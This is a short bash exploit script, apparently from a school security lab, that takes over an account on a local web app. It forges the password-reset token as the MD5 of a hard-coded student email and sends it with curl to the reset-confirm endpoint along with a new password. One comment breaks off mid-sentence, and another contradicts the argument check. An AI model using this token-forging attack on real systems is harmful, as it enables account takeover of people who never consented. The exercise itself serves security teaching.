#!/usr/bin/env bash
#APP="http://192.168.56.101:4942"
APP="http://localhost:4942"
EMAIL="benjamin@student.42.tech"

# --- Controle des arguments : email (1) + nouveau mot de passe (2) attendus
if [ "$#" -ne 1 ]; then
    echo "usage: bash script.sh <nouveau_mot_de_passe>" >&2
    exit 1
fi

NEW_PASSWORD="$1"

# --- Faille "token previsible" : le token de reset vaut md5(email). On le FORGE
#     nous-memes, sans rien demander au serveur.
#     (printf '%s' = pas de saut de ligne a la fin, sinon le md5 serait faux)
TOKEN=$(printf '%s' "$EMAIL" | md5sum | cut -d' ' -f1)

# --- Variante faille "token fuite au client" : au lieu de le forger, on peut
echo "[*] Token obtenu : $TOKEN"

# --- Etape 2 : confirmer le changement avec email + token + nouveau mot de passe
curl -i -X POST "$APP/reset-password/confirm" \
  --data-urlencode "email=$EMAIL" \
  --data-urlencode "token=$TOKEN" \
  --data-urlencode "new_password=$NEW_PASSWORD"
